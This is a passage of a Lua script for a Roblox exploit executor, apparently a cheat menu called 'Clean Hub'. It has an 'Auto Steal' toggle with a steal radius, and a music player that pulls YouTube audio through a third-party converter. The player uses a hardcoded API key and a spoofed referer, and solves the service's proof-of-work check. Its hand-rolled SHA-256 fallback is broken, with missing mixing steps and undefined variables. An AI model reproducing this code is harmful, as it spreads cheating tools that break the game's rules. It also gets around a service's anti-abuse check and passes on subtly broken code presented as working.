	lbl.TextSize=10
	lbl.TextXAlignment=Enum.TextXAlignment.Left
	lbl.TextTruncate=Enum.TextTruncate.AtEnd
	local box=Instance.new("Frame",row)
	box.Size=UDim2.new(0,SEG_W*#options+4,0,20)
	box.Position=UDim2.new(1,-(SEG_W*#options+10),0.5,-10)
	box.BackgroundColor3=C.inputBg
	box.BackgroundTransparency=0.2
	box.BorderSizePixel=0
	box.ZIndex=7
	mkCorner(box,10)
	local boxStroke=mkStroke(box,C.inputBorder,1)
	boxStroke.Transparency=0.25
	local knob=Instance.new("Frame",box)
	knob.Size=UDim2.new(0,SEG_W,1,-4)
	knob.Position=UDim2.new(0,2,0,2)
	knob.BackgroundColor3=WHITE_PURE
	knob.BorderSizePixel=0
	knob.ZIndex=8
	mkCorner(knob,8)
	local knobGrad=Instance.new("UIGradient",knob)
	knobGrad.Color=ColorSequence.new(Color3.fromRGB(255,60,75),Color3.fromRGB(160,0,20))
	knobGrad.Rotation=90
	local buttons={}
	local function paint(value,instant)
		for index,option in ipairs(options)do
			local active=option==value
			if active then
				local goal=UDim2.new(0,2+(index-1)*SEG_W,0,2)
				if instant then
					knob.Position=goal
				else
					TweenService:Create(knob,TweenInfo.new(0.2,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),
						{Position=goal}):Play()
				end
			end
			if buttons[option]then
				buttons[option].TextColor3=active and WHITE_PURE or Theme.c(170,140,146)
			end
		end
	end
	for index,option in ipairs(options)do
		local button=Instance.new("TextButton",box)
		button.Size=UDim2.new(0,SEG_W,1,0)
		button.Position=UDim2.new(0,2+(index-1)*SEG_W,0,0)
		button.BackgroundTransparency=1
		button.Text=option
		button.Font=Enum.Font.GothamBlack
		button.TextSize=10
		button.AutoButtonColor=false
		button.ZIndex=9
		buttons[option]=button
		button.MouseButton1Click:Connect(function()
			onPick(option)
			Config.request()
		end)
	end
	paint(current,true)
	addToColumn(col,row)
	return function(value)
		paint(value,false)
	end,row
end
makeGapInCol(leftCol,4)
makeSectionHeaderInCol(leftCol,"Steal")
makeGapInCol(leftCol,2)
UI.toggles.autoSteal,UI.autoStealLabel,UI.autoStealRow=makeToggleRowInCol(leftCol,"Auto Steal",false,function(on)
	if on then
		if not Steal.start()and UI.toggles.autoSteal then
			UI.toggles.autoSteal(false)
		end
	else
		Steal.stop()
	end
end)
UI.setStealMode=makeSegmentRowInCol(leftCol,"Steal Mode",{"V1","V2"},Steal.settings.Mode,function(mode)
	Steal.setMode(mode)
end)
table.insert(Steal.modeListeners,function(mode)
	if UI.setStealMode then
		UI.setStealMode(mode)
	end
end)
UI.inputs.stealRadius=makeInputRowInCol(leftCol,"Steal Radius",Steal.settings.StealRadius,function(n)
	if n>=5 and n<=300 then
		Steal.setRadius(math.floor(n+0.5))
		UI.inputs.stealRadius.Text=tostring(Steal.settings.StealRadius)
	else
		if UI.inputs.stealRadius then
			UI.inputs.stealRadius.Text=tostring(Steal.settings.StealRadius)
		end
	end
end)
local Music={ready=false}
do
	makeGapInCol(leftCol,4)
	makeSectionHeaderInCol(leftCol,"Music")
	makeGapInCol(leftCol,2)
	local row=Instance.new("Frame")
	row.Name="CleanHubMusicRow"
	row.Size=UDim2.new(1,0,0,34)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	mkRowCard(row)
	local lbl=Instance.new("TextLabel",row)
	lbl.Size=UDim2.new(1,-90,1,0)
	lbl.Position=UDim2.new(0,6,0,0)
	lbl.BackgroundTransparency=1
	lbl.Text="Music Player"
	lbl.TextColor3=C.rowLabel
	lbl.Font=Enum.Font.GothamBold
	lbl.TextSize=10
	lbl.TextXAlignment=Enum.TextXAlignment.Left
	lbl.TextTruncate=Enum.TextTruncate.AtEnd
	Music.rowLabel=lbl
	local face=Instance.new("Frame",row)
	face.Name="OpenMusicFace"
	face.AnchorPoint=Vector2.new(1,0.5)
	face.Position=UDim2.new(1,-9,0.5,0)
	face.Size=UDim2.new(0,66,0,20)
	face.BackgroundColor3=WHITE_PURE
	face.BorderSizePixel=0
	face.ZIndex=7
	mkCorner(face,10)
	local faceGrad=Instance.new("UIGradient",face)
	faceGrad.Rotation=90
	faceGrad.Color=ColorSequence.new(Color3.fromRGB(255,56,72),Color3.fromRGB(150,0,18))
	local faceStroke=mkStroke(face,Color3.fromRGB(255,80,95),1)
	faceStroke.Transparency=0.35
	local eq=Instance.new("Frame",face)
	eq.Name="OpenMusicEqBox"
	eq.Position=UDim2.new(0,10,0,4)
	eq.Size=UDim2.new(0,11,0,12)
	eq.BackgroundTransparency=1
	eq.ZIndex=8
	Music.eqBars={}
	for i=1,3 do
		local bar=Instance.new("Frame",eq)
		bar.Name="OpenMusicEq"
		bar.AnchorPoint=Vector2.new(0,1)
		bar.Position=UDim2.new(0,(i-1)*4,1,0)
		bar.Size=UDim2.new(0,3,0,2+i*3)
		bar.BackgroundColor3=WHITE_PURE
		bar.BorderSizePixel=0
		bar.ZIndex=8
		mkCorner(bar,1)
		Music.eqBars[i]=bar
	end
	local openTxt=Instance.new("TextLabel",face)
	openTxt.Name="OpenMusicText"
	openTxt.Position=UDim2.new(0,22,0,0)
	openTxt.Size=UDim2.new(1,-26,1,0)
	openTxt.BackgroundTransparency=1
	openTxt.Text="OPEN"
	openTxt.Font=Enum.Font.GothamBlack
	openTxt.TextSize=10
	openTxt.TextColor3=WHITE_PURE
	openTxt.ZIndex=8
	local openBtn=Instance.new("TextButton",row)
	openBtn.Name="OpenMusic"
	openBtn.AnchorPoint=Vector2.new(1,0.5)
	openBtn.Position=UDim2.new(1,-9,0.5,0)
	openBtn.Size=UDim2.new(0,66,0,20)
	openBtn.BackgroundTransparency=1
	openBtn.BorderSizePixel=0
	openBtn.Text=""
	openBtn.AutoButtonColor=false
	openBtn.ZIndex=9
	openBtn.MouseEnter:Connect(function()
		TweenService:Create(face,TweenInfo.new(0.12),{BackgroundTransparency=0.2}):Play()
	end)
	openBtn.MouseLeave:Connect(function()
		TweenService:Create(face,TweenInfo.new(0.12),{BackgroundTransparency=0}):Play()
	end)
	openBtn.MouseButton1Click:Connect(function()
		if Music.open then
			Music.open()
		end
	end)
	Music.openButton=openBtn
	addToColumn(leftCol,row)
end
function Music.build()
	local SoundService=game:GetService("SoundService")
	local C3=Theme.c
	local RED=C3(255,34,51)
	local SONGS="Clean Hub Songs"
	local LEGACY="Real Scam Songs"
	do
		local oldSound=SoundService:FindFirstChild("CleanHubMusicSound")
		if oldSound and oldSound:IsA("Sound")then
			pcall(function()
				oldSound:Stop()
				oldSound:Destroy()
			end)
		end
	end
	local uiVisual={}
	local M={alive=true,tracks={},results={},queue={},mode="search",filter="all",connections={},
		playingToken=0,repeatMode=0,volume=0.65}
	uiVisual.music=M
	Music.state=M
	local env=(function()
		if type(getgenv)=="function"then
			local ok,value=pcall(getgenv)
			if ok and type(value)=="table"then
				return value
			end
		end
		return _G
	end)()
	local fileRead=env.readfile or readfile or(syn and syn.readfile)
	local fileWrite=env.writefile or writefile or(syn and syn.writefile)
	local fileExists=env.isfile or isfile
	local fileList=env.listfiles or listfiles
	local asset=env.getcustomasset or getcustomasset or env.getsynasset or getsynasset
	local HS=HttpService
	local requestData=(function()
		local transports,seen={},{}
		local function add(fn)
			if type(fn)=="function"and not seen[fn]then
				seen[fn]=true
				transports[#transports+1]=fn
			end
		end
		add(env.request)
		add(request)
		if type(env.http)=="table"then
			add(env.http.request)
		end
		if type(http)=="table"then
			add(http.request)
		end
		if type(env.syn)=="table"then
		end
		if type(syn)=="table"then
		end
		local function normalize(response,parseBody)
			if type(response)=="string"then
				response={Body=response,StatusCode=200}
			end
			if type(response)~="table"then
				error("Respuesta HTTP inválida.",0)
			end
			local code=tonumber(response.StatusCode or response.Status or response.status_code or response.status)or 200
			if code<200 or code>=300 then
				error("HTTP "..tostring(code),0)
			end
			if response.Success==false then
				error("La petición HTTP falló.",0)
			end
			local body=response.Body or response.body
			if type(body)~="string"or body==""then
				error("Respuesta HTTP vacía.",0)
			end
			if parseBody then
				return parseBody(body)
			end
			return{StatusCode=code,Body=body,Headers=response.Headers or response.headers}
		end
		return function(options,parseBody)
			local method=tostring(options.Method or"GET"):upper()
			local lastError="HTTP no disponible en este ejecutor."
			local count=method=="GET"and#transports or math.min(#transports,1)
			for index=1,count do
				local ok,value=pcall(function()
					return normalize(transports[index](options),parseBody)
				end)
				if ok then
					return value
				end
				lastError=tostring(value)
			end
			if method=="GET"then
				local ok,value=pcall(function()
				end)
				if ok then
					return value
				end
				lastError=tostring(value)
			end
			error(lastError,0)
		end
	end)()
	local function requestJSON(url,requireResults)
		return requestData({Url=url,Method="GET",Timeout=15,Headers={Accept="application/json"}},
			function(body)
				body=body:gsub("^\239\187\191","")
				local data=HS:JSONDecode(body)
				if type(data)~="table"or(requireResults and type(data.results)~="table")then
					error("Respuesta del buscador inválida.",0)
				end
				return data
			end)
	end
	local function jsonRead(path,fallback)
		if type(fileRead)~="function"then
			return fallback
		end
		local ok,data=pcall(function()
			return HS:JSONDecode(fileRead(path))
		end)
		return ok and type(data)=="table"and data or fallback
	end
	local function jsonWrite(path,data)
		if type(fileWrite)~="function"then
			return false
		end
		return pcall(function()
			fileWrite(path,HS:JSONEncode(data))
		end)
	end
	local function exists(path)
		if type(fileExists)=="function"then
			local ok,result=pcall(fileExists,path)
			return ok and result==true
		end
		return false
	end
	local function listen(signal,fn)
		local c=signal:Connect(fn)
		M.connections[#M.connections+1]=c
		return c
	end
	local function folders()
		local make=env.makefolder or makefolder
		if type(make)~="function"then
			return
		end
		for _,path in ipairs({SONGS,SONGS.."/Musics",SONGS.."/Local Audios",SONGS.."/Roblox IDS",
			SONGS.."/Internal"})do
			pcall(make,path)
		end
	end
	folders()
	M.metadata=jsonRead(SONGS.."/Internal/Tracks.json",nil)or jsonRead(LEGACY.."/Internal/Tracks.json",{})
	M.saved=jsonRead(SONGS.."/Internal/CleanHubMusic.json",nil)
		or jsonRead(LEGACY.."/Internal/RealScamMusic.json",{})
	M.volume=math.clamp(tonumber(M.saved.volume)or 0.65,0,1)
	M.repeatMode=math.clamp(tonumber(M.saved.repeatMode)or 0,0,2)
	M.favoriteData=jsonRead(SONGS.."/Internal/Data.json",nil)
		or jsonRead(LEGACY.."/Internal/Data.json",{{Key="",Favorites={}}})
	if type(M.favoriteData[1])~="table"then
		M.favoriteData={{Key="",Favorites={}}}
	end
	M.favorites={}
	for _,id in ipairs(M.favoriteData[1].Favorites or{})do
		M.favorites[tostring(id)]=true
	end
	local audioIO=(function()
		local tbl12={
			1116352408,1899447441,3049323471,3921009573,961987163,1508970993,2453635748,2870763221,
			3624381080,310598401,607225278,1426881987,1925078388,2162078206,2614888103,3248222580,
			3835390401,4022224774,264347078,604807628,770255983,1249150122,1555081692,1996064986,
			2554220882,2821834349,2952996808,3210313671,3336571891,3584528711,113926993,338241895,
			666307205,773529912,1294757372,1396182291,1695183700,1986661051,2177026350,2456956037,
			2730485921,2820302411,3259730800,3345764771,3516065817,3600352804,4094571909,275423344,
			430227734,506948616,659060556,883997877,958139571,1322822218,1537002063,1747873779,
			1955562222,2024104815,2227730452,2361852424,2428436474,2756734187,3204031479,3329325298,
		}
		local fn6=bit32.rrotate
		local fn7=function(...)
			local v18=table.pack(...)
			local n8=0
			for i=1,select("#",...)do
				n8=bit32.band(n8+select(i,table.unpack(v18,1,v18.n)),4294967295)
			end
			return n8
		end
		local fn8=function(arg)
			local n8=#arg
			local tbl13={string.byte(arg,1,n8)}
			local n9=n8*8
			tbl13[#tbl13+1]=128
			while#tbl13%64~=56 do
				tbl13[#tbl13+1]=0
			end
			local n10=math.floor(n9/4294967296)
			local n11=n9%4294967296
			for i=24,0,-8 do
				tbl13[#tbl13+1]=bit32.band(bit32.rshift(n10,i),255)
			end
			for i=24,0,-8 do
				tbl13[#tbl13+1]=bit32.band(bit32.rshift(n11,i),255)
			end
			local n12=1779033703
			local n13=3144134277
			local n14=1013904242
			local n15=2773480762
			local n16=1359893119
			local n17=2600822924
			local n18=528734635
			local n19=1541459225
			for i=1,#tbl13,64 do
				local tbl14={}
				for i2=0,15 do
					local n20=i+i2*4
					tbl14[i2+1]=bit32.bor(bit32.lshift(tbl13[n20],24),bit32.lshift(tbl13[n20+1],16),
						bit32.lshift(tbl13[n20+2],8),tbl13[n20+3])
				end
				for i2=17,64 do
					local v18=tbl14[i2-15]
					local v19=tbl14[i2-2]
					tbl14[i2]=fn7(tbl14[i2-16],v20,tbl14[i2-7],v21)
				end
				local v18=n16
				local v19=n17
				local v20=n18
				local v21=n19
				local v22=n12
				local v23=n13
				local v24=n14
				local v25=n15
				for i2=1,64 do
					local v26=tbl12[i2]
					local v27=tbl14[i2]
					local v28=fn7(
						v21,
						v26,
						v27
					)
					local v31=fn7(v29,v30)
					local v32=fn7(v25,v28)
					v21=v20
					v25=v24
					v20=v19
					v24=v23
					v19=v18
					v23=v22
					v18=v32
					v22=fn7(v28,v31)
				end
				n12=fn7(n12,v22)
				n13=fn7(n13,v23)
				n14=fn7(n14,v24)
				n15=fn7(n15,v25)
				n16=fn7(n16,v18)
				n17=fn7(n17,v19)
				n18=fn7(n18,v20)
				n19=fn7(n19,v21)
			end
			return string.format("%08x%08x%08x%08x%08x%08x%08x%08x",n12,n13,n14,n15,n16,n17,n18,n19)
		end
		local nativeHash
		local function addHash(fn)
			if nativeHash or type(fn)~="function"then
				return
			end
			local ok,digest=pcall(fn,"","sha256")
			if ok and type(digest)=="string"
				and digest:lower()=="e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"then
				nativeHash=fn
			end
		end
		if type(env.crypt)=="table"then
			addHash(env.crypt.hash)
		end
		if type(crypt)=="table"then
			addHash(crypt.hash)
		end
		if type(syn)=="table"and type(syn.crypt)=="table"then
			addHash(syn.crypt.hash)
		end
		local digest=function(value)
			if nativeHash then
				return nativeHash(value,"sha256"):lower()
			end
			return fn8(value)
		end
		local function check(job)
			if not M.alive or not job.active or job.token~=M.playingToken then
				error("Reproducción cancelada.",0)
			end
			if os.clock()>=job.deadline then
				error("La descarga tardó demasiado. Vuelve a intentarlo.",0)
			end
		end
		local function status(job,message)
			check(job)
			M.toast(message)
		end
		local function call(fn,job,seconds,message)
			check(job)
			local done,values=false,nil
			local worker=task.spawn(function()
				values=table.pack(pcall(fn))
				done=true
			end)
			local deadline=math.min(job.deadline,os.clock()+seconds)
			while not done do
				local valid,reason=pcall(check,job)
				if not valid or os.clock()>=deadline then
					if worker and type(task.cancel)=="function"then
						pcall(task.cancel,worker)
					end
					if not valid then
						error(reason,0)
					end
					error(message or"El servidor de audio no respondió. Inténtalo de nuevo.",0)
				end
				task.wait(0.03)
			end
			check(job)
			if not values[1]then
				error(values[2],0)
			end
			return table.unpack(values,2,values.n)
		end
		local solve=function(salt,difficulty,job)
			local zeros=tonumber(difficulty)
			if type(salt)~="string"or not zeros or zeros%1~=0 or zeros<0 or zeros>6 then
				error("El servidor envió una verificación de audio inválida.",0)
			end
			local prefix=string.rep("0",zeros)
			local base,nonce=salt..":",0
			local deadline=math.min(job.deadline,os.clock()+18)
			local nextYield=os.clock()+0.004
			check(job)
			while true do
				if digest(base..tostring(nonce)):sub(1,zeros)==prefix then
					return tostring(nonce)
				end
				nonce=nonce+1
				local now=os.clock()
				if now>=nextYield then
					check(job)
					if now>=deadline then
						error("La verificación de audio tardó demasiado. Vuelve a intentarlo.",0)
					end
					task.wait()
					nextYield=os.clock()+0.004
				end
			end
		end
		local endpoint="https://p.savenow.to"
		local apiKey="dfcb6d76f2f6a9894gjkege8a4ab232222"
		local cachedToken,expiresAt=nil,0
		local function headers(token,json)
			local result={accept="application/json",["accept-language"]="es-MX,es;q=0.9,en;q=0.7",
				referer="https://en.loader.to/"}
			if token then
				result.authorization="Bearer "..token
			end
			if json then
				result["content-type"]="application/json"
			end
			return result
		end
		local function json(options,job)
			options.Timeout=15
			return call(function()
				local response=requestData(options)
				local body=response.Body or response.body
				if type(body)~="string"then
					error("El servidor de audio no devolvió datos.",0)
				end
				local data=HS:JSONDecode((body:gsub("^\239\187\191","")))
				if type(data)~="table"then
					error("Respuesta del servidor de audio inválida.",0)
				end
				return data
			end,job,20)
		end
		local function authenticate(job)
			if cachedToken and os.time()<expiresAt-30 then
				return cachedToken
			end
			status(job,"Preparando descarga…")
			local challenge=json({Url=endpoint.."/api/pow/challenge",Method="GET",Headers=headers()},job)
			if challenge.salt==nil or challenge.difficulty==nil or challenge.expires_at==nil
				or challenge.signature==nil then
				error("El servidor no pudo preparar la descarga. Inténtalo de nuevo.",0)
			end
			local nonce=solve(challenge.salt,challenge.difficulty,job)
			check(job)
			local verified=json({
				Url=endpoint.."/api/pow/verify",
				Method="POST",
				Headers=headers(nil,true),
				Body=HS:JSONEncode({
					salt=challenge.salt,
					difficulty=challenge.difficulty,
					expires_at=challenge.expires_at,
					signature=challenge.signature,
					nonce=nonce,
				}),
			},job)
			if verified.success~=true or type(verified.token)~="string"or verified.token==""then
				error("El servidor rechazó la verificación de audio. Vuelve a intentarlo.",0)
			end
			check(job)
			cachedToken=verified.token
			expiresAt=tonumber(verified.expires_at)or tonumber(challenge.expires_at)or os.time()+300
			return cachedToken
		end
		local function links(data)
			local result,seen={},{}
			local function add(url)
				if type(url)=="string"and url:match("^https?://")and not seen[url]and#result<4 then
					result[#result+1]=url
					seen[url]=true
				end
			end
			add(data.download_url)
			if type(data.alternative_download_urls)=="table"then
				for _,entry in ipairs(data.alternative_download_urls)do
					add(type(entry)=="table"and entry.url or entry)
				end
			end
			return result
		end
		local function resolve(id,job)
			local token=authenticate(job)
			local authHeaders=headers(token)
			status(job,"Preparando audio…")
			local data=json({
				Url=endpoint.."/api/v2/download?format=mp3&url="
					..HS:UrlEncode("https://www.youtube.com/watch?v="..id).."&apikey="..apiKey,
				Method="GET",
				Headers=authHeaders,
			},job)
			if data.success==false then
				cachedToken=nil
				error("El servidor no pudo convertir esta canción. Intenta de nuevo.",0)
			end
			local ready=links(data)
			if#ready>0 then
				return ready
			end
			local progressURL=data.progress_url
			if type(progressURL)=="string"and progressURL:sub(1,1)=="/"then
				progressURL=endpoint..progressURL
			end
			if type(progressURL)~="string"or not progressURL:match("^https?://")then
				error("El servidor no devolvió una descarga de audio.",0)
			end
			local deadline=math.min(job.deadline,os.clock()+65)
			while os.clock()<deadline do
				check(job)
				data=json({Url=progressURL,Method="GET",Headers=authHeaders},job)
				if data.success==false or data.error then
					error("La conversión de audio falló. Intenta con otra canción.",0)
				end
				ready=links(data)
				if#ready>0 then
					return ready
				end
				local progress=tonumber(data.progress)
				if progress then
					status(job,"Convirtiendo audio · "
						..tostring(math.max(0,math.min(99,math.floor(progress/10)))).."%")
				else
					status(job,"Convirtiendo audio…")
				end
				task.wait(1.5)
			end
			error("El servidor tardó demasiado en convertir el audio. Vuelve a intentarlo.",0)
		end
		return{resolve=resolve,call=call,check=check,status=status,digest=digest}
	end)()
	Music.digest=audioIO.digest
	local function save()
		M.saved.likedTracks={}
		for _,t in pairs(M.tracks)do
			if M.favorites[t.id]then
				M.saved.likedTracks[#M.saved.likedTracks+1]={kind=t.kind,id=t.id,name=t.name,
					artist=t.artist,url=t.url,path=t.path,saved=t.saved}
			end
		end
		local favorites={}
		for id in pairs(M.favorites)do
			favorites[#favorites+1]=id
		end
		M.favoriteData[1]=M.favoriteData[1]or{Key=""}
		M.favoriteData[1].Favorites=favorites
		jsonWrite(SONGS.."/Internal/Data.json",M.favoriteData)
		jsonWrite(SONGS.."/Internal/Tracks.json",M.metadata)
		M.saved.volume=M.volume
		M.saved.repeatMode=M.repeatMode
		jsonWrite(SONGS.."/Internal/CleanHubMusic.json",M.saved)
	end
	function M.like(t)
		M.upsert(t)
		M.favorites[t.id]=not M.favorites[t.id]or nil
		if M.favorites[t.id]then
			M.metadata[t.id]={name=t.name,author=t.artist}
		end
		save()
		if M.render then
			M.render()
		end
	end
	function M.toast(text)end
	local function trackKey(t)
		return t.kind..":"..tostring(t.id)
	end
	function M.upsert(t)
		t.id=tostring(t.id)
		t.key=trackKey(t)
		local old=M.tracks[t.key]
		if old then
			for key,value in pairs(t)do
				old[key]=value
			end
			return old
		end
		M.tracks[t.key]=t
		return t
	end
	function M.scan()
		if type(fileList)~="function"then
			return
		end
		for _,folder in ipairs({
			{"Musica",LEGACY.."/Musics",".mp3"},
			{"Local",LEGACY.."/Local Audios",".mp3"},
			{"Roblox",LEGACY.."/Roblox IDS",".rbx"},
			{"Musica",SONGS.."/Musics",".mp3"},
			{"Local",SONGS.."/Local Audios",".mp3"},
			{"Roblox",SONGS.."/Roblox IDS",".rbx"},
		})do
			local ok,files=pcall(fileList,folder[2])
			if ok and type(files)=="table"then
				for _,path in ipairs(files)do
					local name=tostring(path):match("[^/\\]+$")
					if name and name:sub(-#folder[3]):lower()==folder[3]then
						local id=name:sub(1,-#folder[3]-1)
						if id~="LvvrO6JifEA"and id~="TAn5b0_j64s"then
							local meta=M.metadata[id]or{}
							M.upsert({
								kind=meta.kind or folder[1],
								id=meta.sourceId or id,
								path=path,
								url=meta.url,
								saved=true,
								name=meta.name or id,
								artist=meta.author or(folder[1]=="Local"and"Audio local"or"Biblioteca"),
							})
						end
					end
				end
			end
		end
	end
	M.scan()
	for _,t in ipairs(M.saved.imports or{})do
		if type(t)=="table"and t.id and t.kind then
			M.upsert(t)
		end
	end
	for _,t in ipairs(M.saved.likedTracks or{})do
		if type(t)=="table"and t.id and(t.kind=="Musica"or t.kind=="Roblox"or t.kind=="Local")then
			M.upsert(t)
			M.favorites[tostring(t.id)]=true
		end
	end
	for id in pairs(M.favorites)do
		local found=false
		for _,t in pairs(M.tracks)do
			if t.id==id then
				found=true
				break
			end
		end
		local meta=M.metadata[id]
		if not found and type(meta)=="table"and type(meta.name)=="string"then
			local kind=id:match("^%d+$")and"Roblox"or(id:match("^https?://")and"Local"or"Musica")
			M.upsert({kind=kind,id=id,name=meta.name,artist=meta.author or"",
				url=kind=="Local"and id or nil})
		end
	end
	M.sound=Instance.new("Sound")
	M.sound.Name="CleanHubMusicSound"
	M.sound.Volume=M.volume
	M.sound.Parent=SoundService
	function M.catalog()
		local result={}
		for _,t in pairs(M.tracks)do
			if M.favorites[t.id]then
				result[#result+1]=t
			end
		end
		table.sort(result,function(a,b)
			return tostring(a.name):lower()<tostring(b.name):lower()
		end)
		return result
	end
	local function validAudio(bytes)
		if type(bytes)~="string"or#bytes<128 then
			return false
		end
		local head=bytes:sub(1,128):lower():match("^%s*(.*)")or""
		return not head:match("^[<{%[]")and not head:match("^error[:%s]")
	end
	local function performDownload(t,job)
		audioIO.check(job)
		if t.kind=="Roblox"then
			return"rbxassetid://"..t.id
		end
		if t.path and exists(t.path)and type(asset)=="function"then
			local id=audioIO.call(function()
				return asset(t.path)
			end,job,10)
			if type(id)=="string"and id~=""then
				return id
			end
		end
		if type(fileWrite)~="function"or type(asset)~="function"then
			error("Tu ejecutor no admite audio local. Usa un ID de Roblox.",0)
		end
		local urls=t.url and{t.url}or audioIO.resolve(t.id,job)
		local lastError="No se pudo descargar un archivo de audio válido."
		for _,url in ipairs(urls)do
			audioIO.status(job,"Descargando audio…")
			local ok,bytes=pcall(audioIO.call,function()
				local response=requestData({Url=url,Method="GET",Timeout=20})
				return response.Body or response.body
			end,job,25)
			audioIO.check(job)
			if ok and validAudio(bytes)then
				local safeId=t.id:gsub("[^%w_-]",""):sub(1,88)
				local path=(t.kind=="Local"and SONGS.."/Local Audios/"or SONGS.."/Musics/")..safeId..".mp3"
				audioIO.status(job,"Guardando audio…")
				local wrote=audioIO.call(function()
					return fileWrite(path,bytes)
				end,job,10)
				if wrote==false then
					error("No se pudo guardar el audio en tu dispositivo.",0)
				end
				audioIO.status(job,"Cargando audio…")
				local id=audioIO.call(function()
					return asset(path)
				end,job,10)
				if type(id)~="string"or id==""then
					error("Tu ejecutor no pudo abrir el audio descargado.",0)
				end
				audioIO.check(job)
				t.path,t.saved=path,true
				M.metadata[safeId]={name=t.name,author=t.artist,sourceId=t.id,kind=t.kind,url=t.url}
				M.metadata[t.id]=M.metadata[safeId]
				save()
				return id
			end
			if not ok then
				lastError=tostring(bytes)
			end
		end
		error(lastError,0)
	end
	M.inflight={}
	function M.download(t,token)
		local key=t.key or trackKey(t)
		local previous=M.inflight[key]
		if type(previous)=="table"then
			previous.active=false
		end
		local job={active=true,token=token or M.playingToken,deadline=os.clock()+110}
		M.inflight[key]=job
		local ok,result=pcall(audioIO.call,function()
			return performDownload(t,job)
		end,job,110)
		job.active=false
		if M.inflight[key]==job then
			M.inflight[key]=nil
		end
		if not ok then
			error(result,0)
		end
		return result
	end
	function M.play(t,queue)
		if not t or not M.alive then
			return
		end
		M.playingToken=M.playingToken+1
		local token=M.playingToken
		M.sound:Stop()
		M.sound.SoundId=""
		M.current,M.loading,M.lastDownloadError=t,true,nil
		M.queue=queue or M.catalog()
		M.toast("Cargando "..t.name.."…")
		if M.render then
			M.render()
		end
		task.spawn(function()
			local ok,result=pcall(function()
				local id=M.download(t,token)
				if not M.alive or token~=M.playingToken then
					error("Reproducción cancelada.",0)
				end
				M.sound.SoundId=id
				M.sound.TimePosition=0
				M.sound.Volume=M.volume
				M.toast("Cargando audio…")
				local deadline=os.clock()+15
				while not M.sound.IsLoaded do
					if not M.alive or token~=M.playingToken then
						error("Reproducción cancelada.",0)
					end
					if os.clock()>=deadline then
						error("El audio se descargó, pero no pudo cargarse. Vuelve a intentarlo.",0)
					end
					task.wait(0.05)
				end
				if not M.alive or token~=M.playingToken then
					error("Reproducción cancelada.",0)
				end
				M.sound:Play()
			end)
			if not M.alive or token~=M.playingToken then
				return
			end
			M.loading=false
			if ok then
				M.toast("")
			else
				M.lastDownloadError=tostring(result)
				M.sound:Stop()
				M.sound.SoundId=""
				M.toast((M.lastDownloadError:gsub("^.-:%d+: ","")))
			end
			if M.render then
				M.render()
			elseif M.sync then
				M.sync()
			end
		end)
	end
	function M.toggle()
		if M.loading then
			M.playingToken=M.playingToken+1
			M.loading=false
			M.toast("")
			return
		end
		if not M.current then
			local list=M.catalog()
			if list[1]then
				M.play(list[1],list)
			else
				M.toast("Busca una canción o agrega un audio.")
			end
			return
		end
		if M.sound.Playing then
			M.sound:Pause()
		elseif M.sound.SoundId~=""then
			M.sound:Resume()
		else
			M.play(M.current,M.queue)
		end
		if M.sync then
			M.sync()
		end
	end
	function M.step(delta)
		local queue=M.queue
		if#queue==0 then
			queue=M.catalog()
		end
		if#queue==0 then
			return
		end
		local index=0
		for i,t in ipairs(queue)do
			if M.current and t.key==M.current.key then
				index=i
				break
			end
		end
		local nextIndex=((index-1+delta)%#queue)+1
		if M.shuffle and#queue>1 then
			nextIndex=math.random(1,#queue)
			if nextIndex==index then
				nextIndex=index%#queue+1
			end
		end
		M.play(queue[nextIndex],queue)
	end
	listen(M.sound.Ended,function()
		if M.alive and M.sync then
			M.sync()
		end
	end)
	local function videoId(text)
		return text:match("youtu%.be/([%w_-]+)")or text:match("[?&]v=([%w_-]+)")
			or text:match("youtube%.com/shorts/([%w_-]+)")
	end
	function M.search(text)
		text=text:match("^%s*(.-)%s*$")
		if text==""then
			return
		end
		M.searchToken=(M.searchToken or 0)+1
		local token=M.searchToken
		M.mode="search"
		M.lastSearchError=nil
		M.toast("Buscando…")
		M.results={}
		if M.render then
			M.render()
		end
		task.spawn(function()
			local ok,result=pcall(function()
				local numeric=text:match("^%d+$")or text:match("rbxassetid://(%d+)")
				if numeric then
					return{{kind="Roblox",id=numeric,name="Roblox "..numeric,artist="Audio de Roblox",
						saved=true}}
				end
				local id=videoId(text)
				if text:match("^https?://")and not id then
					return{{kind="Local",id=text,name=text:match("/([^/?]+)%.mp3")or"Audio por enlace",
						artist="Enlace de audio",url=text,saved=true}}
				end
				if id then
					local loaded,data=pcall(requestJSON,
						"https://ymp-api.ddns.net/info?url="..HS:UrlEncode("https://youtu.be/"..id))
					data=loaded and data or{}
					return{{kind="Musica",id=id,name=data.Name or data.name or data.title or("YouTube "..id),
						artist=data.Author or data.author or"YouTube"}}
				end
				local data=requestJSON("https://ymp-api.ddns.net/search/youtube/free/"..HS:UrlEncode(text),true)
				local rows={}
				for _,r in ipairs(data.results)do
					if type(r)=="table"and r.id then
						rows[#rows+1]={kind="Musica",id=tostring(r.id),name=r.name or r.title or tostring(r.id),
							artist=r.author or"YouTube",duration=r.duration}
					end
				end
				return rows
			end)
			if not M.alive or token~=M.searchToken then
				return
			end
			if ok then
				for _,t in ipairs(result)do
					local existing=M.tracks[trackKey(t)]
					if existing and existing.path then
						t.path=existing.path
						t.saved=existing.saved
					end
					t=M.upsert(t)
					M.results[#M.results+1]=t
					if t.url or t.kind=="Roblox"then
						M.saved.imports=M.saved.imports or{}
						local found=false
						for _,entry in ipairs(M.saved.imports)do
							if entry.id==t.id then
								found=true
								break
							end
						end
						if not found then
							M.saved.imports[#M.saved.imports+1]={kind=t.kind,id=t.id,name=t.name,
								artist=t.artist,url=t.url,saved=true}
						end
					end
				end
				save()
				M.toast(#M.results==0 and"No se encontraron canciones."or"")
			else
				M.lastSearchError=tostring(result)
				M.toast("No se pudo conectar con el buscador. Intenta de nuevo.")
			end
			if M.render then
				M.render()
			end
		end)
	end
	function M.cleanup()
		if not M.alive then
			return
		end
		M.alive=false
		M.playingToken=M.playingToken+1
		M.searchToken=(M.searchToken or 0)+1
		for _,c in ipairs(M.connections)do
			pcall(function()
				c:Disconnect()
			end)
		end
		pcall(function()
			M.sound:Stop()
			M.sound:Destroy()
		end)
		save()
	end
	local TweenS=TweenService
	function uiVisual.new(class,owner,props)
		local object=Instance.new(class)
		for key,value in pairs(props or{})do
			object[key]=value
		end
		object.Parent=owner
		return object
	end
	function uiVisual.round(object,radius)
